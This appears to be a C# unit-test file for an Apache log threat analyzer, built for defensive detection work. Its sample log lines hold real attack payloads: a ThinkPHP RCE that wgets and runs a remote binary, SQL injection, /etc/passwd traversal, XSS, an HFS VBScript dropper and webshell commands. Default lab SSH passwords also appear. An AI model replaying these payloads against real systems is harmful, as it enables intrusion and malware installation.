using System.IO;
using ApacheLogAnalyzer.Models;
using ApacheLogAnalyzer.Services;
using Xunit.Abstractions;

namespace ApacheLogAnalyzer.Tests;

public class AnalyzerTests(ITestOutputHelper output)
{
    private static string? TryGetSamplesDir()
    {
        var dir = AppContext.BaseDirectory;
        for (int i = 0; i < 8 && !string.IsNullOrEmpty(dir); i++)
        {
            var candidate = Path.Combine(dir, "samples");
            if (Directory.Exists(candidate))
                return candidate;
            dir = Directory.GetParent(dir)?.FullName;
        }
        return null;
    }

    [Fact]
    public void Parser_ShouldParse_Combined_Common_And_SpacesInExploitUrl()
    {
        var parser = new ApacheLogParser();

        var common = parser.ParseLine(
            "::1 - - [06/Jul/2019:06:40:46 -0700] \"GET /gitstack/ HTTP/1.1\" 302 -");
        Assert.NotNull(common);
        Assert.Equal("::1", common!.ClientIp);
        Assert.Equal("GET", common.Method);
        Assert.Equal("/gitstack/", common.PathOnly);
        Assert.Equal(302, common.StatusCode);
        Assert.Equal(0, common.ResponseBytes);

        var thinkPhp = parser.ParseLine(
            "178.47.232.191 - - [22/Jan/2019:04:54:22 +0330] \"GET /index.php?s=/index/\\x09hink\\x07pp/invokefunction&function=call_user_func_array&vars[0]=shell_exec&vars[1][]= 'wget http://185.244.25.221/bins/Yowai.x86 -O /tmp/Yowai; chmod 777 /tmp/Yowai; /tmp/Yowai Yowai.x86' HTTP/1.1\" 400 166 \"-\" \"Yowai/2.0\" \"-\"");
        Assert.NotNull(thinkPhp);
        Assert.Equal("178.47.232.191", thinkPhp!.ClientIp);
        Assert.Equal("GET", thinkPhp.Method);
        Assert.Equal("/index.php", thinkPhp.PathOnly);
        Assert.Contains("wget http://185.244.25.221/bins/Yowai.x86", thinkPhp.RawUrl);
        Assert.Equal("HTTP/1.1", thinkPhp.Protocol);
        Assert.Equal(400, thinkPhp.StatusCode);
        Assert.Equal("Yowai/2.0", thinkPhp.UserAgent);
    }

    [Fact]
    public void ThreatEngine_ShouldNotFalsePositive_OnDotsInNormalImageNames()
    {
        var parser = new ApacheLogParser();
        var engine = new ThreatDetectionEngine();

        var normalImage = parser.ParseLine(
            "192.15.6.66 - - [22/Jan/2019:04:36:51 +0330] \"GET /image/28109?name=h29-1...jpg&wh=200x200 HTTP/1.1\" 200 3186 \"-\" \"Dalvik/2.1.0\" \"-\"")!;

        var detections = engine.Analyze([normalImage]);
        Assert.Empty(detections);
    }

    [Fact]
    public void ThreatEngine_ShouldDetect_Sqli_Lfi_Xss_And_Scanner()
    {
        var parser = new ApacheLogParser();
        var engine = new ThreatDetectionEngine();

        var lines = new[]
        {
            "10.0.0.5 - - [10/Dec/2026:12:00:01 +0900] \"GET /item.php?id=1%20UNION%20SELECT%201,2,3 HTTP/1.1\" 200 4120 \"-\" \"sqlmap/1.7\" \"-\"",
            "10.0.0.6 - - [10/Dec/2026:12:00:02 +0900] \"GET /download.php?file=../../../../etc/passwd HTTP/1.1\" 200 1820 \"-\" \"Mozilla/5.0\"",
            "10.0.0.7 - - [10/Dec/2026:12:00:03 +0900] \"GET /search?q=<script>alert(1)</script> HTTP/1.1\" 200 500 \"-\" \"Mozilla/5.0\""
        };

        var entries = lines.Select((l, idx) =>
        {
            var e = parser.ParseLine(l, idx + 1, "test.log")!;
            e.GlobalIndex = idx + 1;
            return e;
        }).ToList();

        var detections = engine.Analyze(entries);

        Assert.Contains(detections, d => d.RuleId == "SIG-SQLI" && d.SourceIp == "10.0.0.5" && d.Severity == ThreatSeverity.Critical);
        Assert.Contains(detections, d => d.RuleId == "SIG-SCANNER-UA" && d.SourceIp == "10.0.0.5");
        Assert.Contains(detections, d => d.RuleId == "SIG-LFI-TRAVERSAL" && d.SourceIp == "10.0.0.6" && d.Severity == ThreatSeverity.Critical);
        Assert.Contains(detections, d => d.RuleId == "SIG-XSS" && d.SourceIp == "10.0.0.7");
    }

    [Fact]
    public async Task AnalyticsService_ShouldDetect_GitStackRceChain_InSampleLog()
    {
        var samplesDir = TryGetSamplesDir();
        if (samplesDir is null) return;
        var sampleFile = Path.Combine(samplesDir, "gitstack_access.log");
        if (!File.Exists(sampleFile)) return;
        var service = new AnalyticsService();

        var result = await service.AnalyzePathsAsync([sampleFile]);

        Assert.Equal(280, result.TotalRequests);
        Assert.Equal(0, result.TotalSkippedLines);
        Assert.Contains(result.Detections, d =>
            d.RuleId == "CHAIN-GITSTACK-RCE" &&
            d.Severity == ThreatSeverity.Critical &&
            d.SourceIp == "192.168.130.134" &&
            d.Description.Contains("CVE-2018-5955") &&
            d.Evidence.Count > 0 &&
            !string.IsNullOrWhiteSpace(d.Recommendation));
    }

    [Fact]
    public async Task AnalyticsService_ShouldAnalyze_EntireSamplesDirectory_AndExportReports()
    {
        var samplesDir = TryGetSamplesDir();
        if (samplesDir is null) return;
        var service = new AnalyticsService();
        var exporter = new ReportExportService();

        var result = await service.AnalyzePathsAsync([samplesDir], includeSubdirectories: true);

        Assert.True(result.LoadedFiles.Count >= 4);
        Assert.True(result.TotalRequests > 30000);
        Assert.True(result.UniqueIpCount > 100);
        Assert.True(result.StatusStats.Count >= 5);
        Assert.True(result.Timeline.Count > 0);

        // Verify key real threats across the 3 sample files
        Assert.Contains(result.Detections, d => d.RuleId == "CHAIN-GITSTACK-RCE" && d.SourceIp == "192.168.130.134");
        Assert.Contains(result.Detections, d => d.RuleId == "SIG-RCE-CMD" && d.SourceIp == "178.47.232.191");
        Assert.Contains(result.Detections, d => d.RuleId == "SIG-MALWARE-UA" && d.SourceIp == "178.47.232.191");
        Assert.Contains(result.Detections, d => d.RuleId == "SIG-CMS-PROBE");

        // Verify HTML and CSV export
        var tempHtml = Path.Combine(Path.GetTempPath(), $"apache_test_{Guid.NewGuid():N}.html");
        var tempCsv = Path.Combine(Path.GetTempPath(), $"apache_test_{Guid.NewGuid():N}.csv");
        try
        {
            await exporter.ExportHtmlReportAsync(result, tempHtml);
            await exporter.ExportDetectionsCsvAsync(result.Detections, tempCsv);

            var htmlContent = await File.ReadAllTextAsync(tempHtml);
            Assert.Contains("Apache 보안 위협 로그 분석 보고서", htmlContent);
            Assert.Contains("CVE-2018-5955", htmlContent);

            var csvContent = await File.ReadAllTextAsync(tempCsv);
            Assert.Contains("192.168.130.134", csvContent);
        }
        finally
        {
            if (File.Exists(tempHtml)) File.Delete(tempHtml);
            if (File.Exists(tempCsv)) File.Delete(tempCsv);
        }
    }

    [Fact]
    public async Task AnalyticsService_ShouldDetect_Threats_InVirtualShodanAttackLog()
    {
        var samplesDir = TryGetSamplesDir();
        if (samplesDir is null) return;
        var sampleFile = Path.Combine(samplesDir, "shodan_attack_access.log");
        if (!File.Exists(sampleFile)) return;
        var service = new AnalyticsService();

        var result = await service.AnalyzePathsAsync([sampleFile]);

        Assert.Equal(30, result.TotalRequests);
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-SQLI");
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-LFI-TRAVERSAL");
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-RCE-CMD");
        Assert.Contains(result.Detections, d => d.SourceIp == "49.233.201.114" && d.RuleId == "SIG-SENSITIVE-FILE");
        Assert.Contains(result.Detections, d => d.SourceIp == "114.132.225.190" && d.RuleId == "SIG-WEBSHELL");
        Assert.Contains(result.Detections, d => d.SourceIp == "114.132.225.190" && d.RuleId == "BEHAV-BRUTEFORCE");
        Assert.Contains(result.Detections, d => d.SourceIp == "114.132.225.190" && d.RuleId == "CUSTOM-SSRF-METADATA");
    }

    [Fact]
    public async Task ShodanService_ShouldSkipPrivateIp_AndLookupTargetIpsWithCaching()
    {
        var shodan = new ShodanService();

        // Private IP should be blocked without API call
        var priv = await shodan.LookupHostAsync("192.168.130.134");
        Assert.False(priv.Success);
        Assert.Contains("사설", priv.ErrorMessage);

        // Live on-demand lookups only run when SHODAN_API is configured locally
        if (string.IsNullOrWhiteSpace(ShodanService.LoadApiKey(out _)))
            return;

        foreach (var ip in new[] { "49.233.201.114", "114.132.225.190" })
        {
            var first = await shodan.LookupHostAsync(ip);
            output.WriteLine($"=== Shodan Result: {ip} ===");
            output.WriteLine($"Success={first.Success}, Source={first.DataSource}, FromCache={first.FromCache}");
            output.WriteLine($"Org={first.Organization}, ISP={first.Isp}, ASN={first.Asn}, Location={first.LocationText}");
            output.WriteLine($"Ports={first.PortsSummaryText}");
            output.WriteLine($"Vulns={first.VulnsText}");
            if (!string.IsNullOrEmpty(first.ErrorMessage))
                output.WriteLine($"Note/Error={first.ErrorMessage}");
            foreach (var svc in first.Services.Take(5))
            {
                output.WriteLine($"  Port {svc.PortLabel}: {svc.ServiceSummary} | Server={svc.ServerHeader} | HTTP={svc.HttpStatus}");
                var preview = svc.HeaderDisplayText.Replace("\r\n", " | ").Replace("\n", " | ");
                output.WriteLine($"    Header: {(preview.Length > 180 ? preview[..180] + "..." : preview)}");
            }

            Assert.True(first.Success, $"Shodan lookup failed for {ip}: {first.ErrorMessage}");
            Assert.False(first.FromCache);

            // Second lookup must return cached result to save API credits
            var second = await shodan.LookupHostAsync(ip);
            Assert.True(second.Success);
            Assert.True(second.FromCache);
        }
    }

    [Fact]
    public void LogTimeFilter_ShouldFilterBy_LastNDays_And_SpecificDaysOfWeek()
    {
        var parser = new ApacheLogParser();
        // 2026-12-01 (Tue), 2026-12-05 (Sat), 2026-12-09 (Wed), 2026-12-11 (Fri), 2026-12-13 (Sun)
        var lines = new[]
        {
            "1.1.1.1 - - [01/Dec/2026:10:00:00 +0900] \"GET /a HTTP/1.1\" 200 100 \"-\" \"UA\"",
            "1.1.1.2 - - [05/Dec/2026:10:00:00 +0900] \"GET /b HTTP/1.1\" 200 100 \"-\" \"UA\"",
            "1.1.1.3 - - [09/Dec/2026:10:00:00 +0900] \"GET /c HTTP/1.1\" 200 100 \"-\" \"UA\"",
            "1.1.1.4 - - [11/Dec/2026:10:00:00 +0900] \"GET /d HTTP/1.1\" 200 100 \"-\" \"UA\"",
            "1.1.1.5 - - [13/Dec/2026:10:00:00 +0900] \"GET /e HTTP/1.1\" 200 100 \"-\" \"UA\""
        };
        var entries = lines.Select((l, i) => parser.ParseLine(l, i + 1, "t.log")!).ToList();

        // 5 days from latest (Dec 13 -> Dec 8..13): should match Dec 9, 11, 13 (3 entries)
        var f5 = new LogTimeFilter { RangeMode = TimeRangeMode.LastNDays, ReferenceMode = ReferenceDateMode.LogLatest, DaysAgo = 5 };
        var r5 = f5.Apply(entries, out _);
        Assert.Equal(3, r5.Count);

        // 10 days from latest (Dec 13 -> Dec 3..13): should match Dec 5, 9, 11, 13 (4 entries)
        var f10 = new LogTimeFilter { RangeMode = TimeRangeMode.LastNDays, ReferenceMode = ReferenceDateMode.LogLatest, DaysAgo = 10 };
        var r10 = f10.Apply(entries, out _);
        Assert.Equal(4, r10.Count);

        // Weekend only (Sat + Sun): Dec 5 (Sat) and Dec 13 (Sun)
        var fWeekend = new LogTimeFilter
        {
            RangeMode = TimeRangeMode.All,
            AllowedDays = [DayOfWeek.Saturday, DayOfWeek.Sunday]
        };
        var rWeekend = fWeekend.Apply(entries, out _);
        Assert.Equal(2, rWeekend.Count);
        Assert.All(rWeekend, e => Assert.True(e.Timestamp.DayOfWeek is DayOfWeek.Saturday or DayOfWeek.Sunday));
    }

    [Fact]
    public async Task SshLogCollector_ShouldDiscoverAndCollectLogs_FromTestLinuxServer()
    {
        // Only run when local test VM 192.168.133.128:22 is reachable
        using var tcp = new System.Net.Sockets.TcpClient();
        var connectTask = tcp.ConnectAsync("192.168.133.128", 22);
        if (await Task.WhenAny(connectTask, Task.Delay(1500)) != connectTask || !tcp.Connected)
            return;

        var ssh = new SshLogCollectorService();
        var req = new SshConnectionRequest
        {
            Host = "192.168.133.128",
            Port = 22,
            Username = "msfadmin",
            Password = "msfadmin",
            UseSudo = true
        };

        var discovery = await ssh.DiscoverWebLogsAsync(req);
        output.WriteLine($"SSH Discovery Success={discovery.Success} | Error={discovery.ErrorMessage}");
        output.WriteLine($"Host={discovery.ServerHostname} | OS={discovery.ServerOsInfo} | Sudo={discovery.SudoStatus}");
        foreach (var d in discovery.CheckedDirectories.Where(x => x.Exists))
            output.WriteLine($"  Existing Dir: {d.Path} -> {d.StatusText}");
        foreach (var f in discovery.DiscoveredFiles)
            output.WriteLine($"  Found File: {f.RemotePath} ({f.SizeText}, modified {f.LastModifiedText})");

        Assert.True(discovery.Success, discovery.ErrorMessage);
        Assert.NotEmpty(discovery.DiscoveredFiles);

        var collected = await ssh.CollectFilesAsync(req, discovery.DiscoveredFiles.Take(5).ToList());
        output.WriteLine($"SSH Collect Success={collected.Success} | Downloaded={collected.DownloadedFiles.Count} | Dir={collected.LocalDirectory}");
        foreach (var w in collected.Warnings)
            output.WriteLine($"  Warning: {w}");

        Assert.True(collected.Success, collected.ErrorMessage);
        Assert.NotEmpty(collected.DownloadedFiles);

        var analytics = new AnalyticsService();
        var analysis = await analytics.AnalyzePathsAsync(collected.DownloadedFiles, customSourceDisplayName: "SSH: 192.168.133.128");
        output.WriteLine($"Analyzed SSH Logs: TotalRequests={analysis.TotalRequests}, UniqueIPs={analysis.UniqueIpCount}, Detections={analysis.ThreatGroupCount}");
        Assert.True(analysis.LoadedFiles.Count > 0);
    }

    [Fact]
    public async Task SshLogCollector_ShouldDiscoverAndCollectDockerContainerLogs_FromKaliServer()
    {
        // Only run when local test VM 192.168.133.145:22 is reachable
        using var tcp = new System.Net.Sockets.TcpClient();
        var connectTask = tcp.ConnectAsync("192.168.133.145", 22);
        if (await Task.WhenAny(connectTask, Task.Delay(1500)) != connectTask || !tcp.Connected)
            return;

        var ssh = new SshLogCollectorService();
        var req = new SshConnectionRequest
        {
            Host = "192.168.133.145",
            Port = 22,
            Username = "kali",
            Password = "kali",
            UseSudo = true,
            IncludeDockerContainers = true
        };

        var discovery = await ssh.DiscoverWebLogsAsync(req);
        output.WriteLine($"Docker SSH Discovery Success={discovery.Success} | Error={discovery.ErrorMessage}");
        output.WriteLine($"Host={discovery.ServerHostname} | OS={discovery.ServerOsInfo} | Sudo={discovery.SudoStatus} | Docker={discovery.DockerStatus}");
        foreach (var c in discovery.DiscoveredContainers)
            output.WriteLine($"  Container: {c.Name} ({c.Image}) | {c.Status} | Logs={c.DiscoveredLogCount}");
        foreach (var f in discovery.DiscoveredFiles)
            output.WriteLine($"  Discovered: [{f.SourceBadgeText}] {f.DisplayPath} ({f.SizeText}, selected={f.IsSelected}, {f.LastModifiedText})");

        Assert.True(discovery.Success, discovery.ErrorMessage);
        Assert.True(discovery.DockerAvailable);
        Assert.NotEmpty(discovery.DiscoveredContainers);

        var dockerSelected = discovery.DiscoveredFiles
            .Where(f => f.SourceType != RemoteLogSourceType.HostFile && f.IsSelected)
            .ToList();
        Assert.NotEmpty(dockerSelected);

        var collected = await ssh.CollectFilesAsync(req, dockerSelected);
        output.WriteLine($"Docker Collect Success={collected.Success} | Downloaded={collected.DownloadedFiles.Count} | Dir={collected.LocalDirectory}");
        foreach (var w in collected.Warnings)
            output.WriteLine($"  Warning: {w}");

        Assert.True(collected.Success, collected.ErrorMessage);
        Assert.NotEmpty(collected.DownloadedFiles);

        var analytics = new AnalyticsService();
        var analysis = await analytics.AnalyzePathsAsync(collected.DownloadedFiles, customSourceDisplayName: "SSH/Docker: 192.168.133.145");
        output.WriteLine($"Analyzed Docker Web Logs: TotalRequests={analysis.TotalRequests}, UniqueIPs={analysis.UniqueIpCount}, Detections={analysis.ThreatGroupCount}");
        foreach (var det in analysis.Detections.Take(8))
            output.WriteLine($"  Threat [{det.SeverityLabel}] {det.Category}: {det.Title} ({det.Count}건)");

        Assert.True(analysis.TotalRequests > 0);
    }

    [Fact]
    public void ThreatEngine_ShouldDetect_AllPcapDerivedPatterns_WithoutDuplicatesOrFalsePositives()
    {
        var loader = new CustomRuleLoader();
        var customRules = loader.LoadRules();

        // Ensure all custom rule IDs are strictly unique
        Assert.Equal(customRules.Count, customRules.Select(r => r.Id).Distinct(StringComparer.OrdinalIgnoreCase).Count());
        Assert.True(customRules.Count >= 9);

        var parser = new ApacheLogParser();
        var engine = new ThreatDetectionEngine();

        var attackLines = new[]
        {
            // 01.pcapng: Unrestricted File Upload + PHP Backdoor in images/ + mquery SQL
            "192.168.206.152 - - [14/Dec/2026:10:00:01 +0900] \"POST /bWAPP/unrestricted_file_upload.php HTTP/1.1\" 200 1200 \"-\" \"Mozilla/5.0\"",
            "192.168.206.152 - - [14/Dec/2026:10:00:02 +0900] \"GET /bWAPP/images/php-backdoor.php?c=ls HTTP/1.1\" 200 840 \"-\" \"Mozilla/5.0\"",
            "192.168.206.152 - - [14/Dec/2026:10:00:03 +0900] \"GET /bWAPP/images/php-backdoor.php?host=localhost&usr=root&mquery=select+*+from+users%3B HTTP/1.1\" 200 1920 \"-\" \"Mozilla/5.0\"",

            // 03_hfs_exploit.pcapng: Rejetto HFS CVE-2014-6287 Macro Injection + wscript VBScript dropper
            "192.168.130.164 - - [14/Dec/2026:10:01:01 +0900] \"GET /?search=%00{.save%7C%25TEMP%25%5CWttdHOW.vbs%7CSet%20x=CreateObject(%22Microsoft.XMLHTTP%22).} HTTP/1.1\" 200 512 \"-\" \"Mozilla/4.0\"",
            "192.168.130.164 - - [14/Dec/2026:10:01:02 +0900] \"GET /?search=%00{.exec%7Cwscript.exe%20//B%20//NOLOGO%20%25TEMP%25%5CWttdHOW.vbs.} HTTP/1.1\" 200 256 \"-\" \"Mozilla/4.0\"",

            // 2026-01-20-Lumma-Stealer: /api/set_agent + act=log
            "10.1.20.101 - - [14/Dec/2026:10:02:01 +0900] \"POST /api/set_agent?id=9BADA70E0E57F241298E11CD1E79C8A1&token=f10567558438afa11fcb591110e8e4c5450a3d&agent=Chrome&act=log HTTP/1.1\" 200 64 \"-\" \"Mozilla/5.0\"",

            // 2026-09-10-AMOS-Stealer: /api/bots/device-info, /api/tasks/ack, /api/feed/register
            "10.9.10.26 - - [14/Dec/2026:10:03:01 +0900] \"POST /api/bots/device-info HTTP/1.1\" 200 32 \"-\" \"curl/8.7.1\"",
            "10.9.10.26 - - [14/Dec/2026:10:03:02 +0900] \"GET /api/tasks/nXRcuuI6xw26GDOLeZiW0w?v=2.2 HTTP/1.1\" 200 128 \"-\" \"curl/8.7.1\"",
            "10.9.10.26 - - [14/Dec/2026:10:03:03 +0900] \"POST /api/tasks/ack HTTP/1.1\" 200 16 \"-\" \"curl/8.7.1\"",

            // 2026-09-24-Macfinder-ClickFix: hex slug ?force=1, /api/shell/agent, /api/credentials, /api/t
            "10.9.24.143 - - [14/Dec/2026:10:04:01 +0900] \"GET /8031e818c7a46?force=1 HTTP/1.1\" 200 4096 \"-\" \"curl/8.7.1\"",
            "10.9.24.143 - - [14/Dec/2026:10:04:02 +0900] \"GET /api/shell/agent HTTP/1.1\" 200 2048 \"-\" \"Go-http-client/1.1\"",
            "10.9.24.143 - - [14/Dec/2026:10:04:03 +0900] \"POST /api/credentials HTTP/1.1\" 200 64 \"-\" \"Go-http-client/1.1\"",
            "10.9.24.143 - - [14/Dec/2026:10:04:04 +0900] \"POST /api/t HTTP/1.1\" 200 16 \"-\" \"Go-http-client/1.1\""
        };

        var benignLines = new[]
        {
            "203.0.113.10 - - [14/Dec/2026:10:05:01 +0900] \"GET /images/logo.png HTTP/1.1\" 200 5412 \"-\" \"Mozilla/5.0\"",
            "203.0.113.10 - - [14/Dec/2026:10:05:02 +0900] \"GET /api/products?id=120&sort=price HTTP/1.1\" 200 3210 \"-\" \"Mozilla/5.0\"",
            "203.0.113.10 - - [14/Dec/2026:10:05:03 +0900] \"GET /?search=wireless+mouse HTTP/1.1\" 200 8420 \"-\" \"Mozilla/5.0\""
        };

        var allEntries = attackLines.Concat(benignLines).Select((l, i) =>
        {
            var e = parser.ParseLine(l, i + 1, "pcap_sim.log")!;
            e.GlobalIndex = i + 1;
            return e;
        }).ToList();

        var detections = engine.Analyze(allEntries, customRules);

        Assert.Contains(detections, d => d.RuleId == "CUSTOM-UPLOAD-ENDPOINT-ABUSE" && d.SourceIp == "192.168.206.152");
        Assert.Contains(detections, d => d.RuleId == "SIG-WEBSHELL" && d.SourceIp == "192.168.206.152" && d.Severity == ThreatSeverity.Critical);
        Assert.Contains(detections, d => d.RuleId == "SIG-SQLI" && d.SourceIp == "192.168.206.152");
        Assert.Contains(detections, d => d.RuleId == "CUSTOM-HFS-MACRO-RCE" && d.SourceIp == "192.168.130.164");
        Assert.Contains(detections, d => d.RuleId == "CUSTOM-LUMMA-STEALER-C2" && d.SourceIp == "10.1.20.101");
        Assert.Contains(detections, d => d.RuleId == "CUSTOM-AMOS-STEALER-C2" && d.SourceIp == "10.9.10.26");
        Assert.Contains(detections, d => d.RuleId == "CUSTOM-CLICKFIX-STAGER" && d.SourceIp == "10.9.24.143");
        Assert.Contains(detections, d => d.RuleId == "CUSTOM-CREDENTIAL-EXFIL-C2" && d.SourceIp == "10.9.24.143");

        // Zero false positives on benign traffic
        Assert.DoesNotContain(detections, d => d.SourceIp == "203.0.113.10");
    }
}
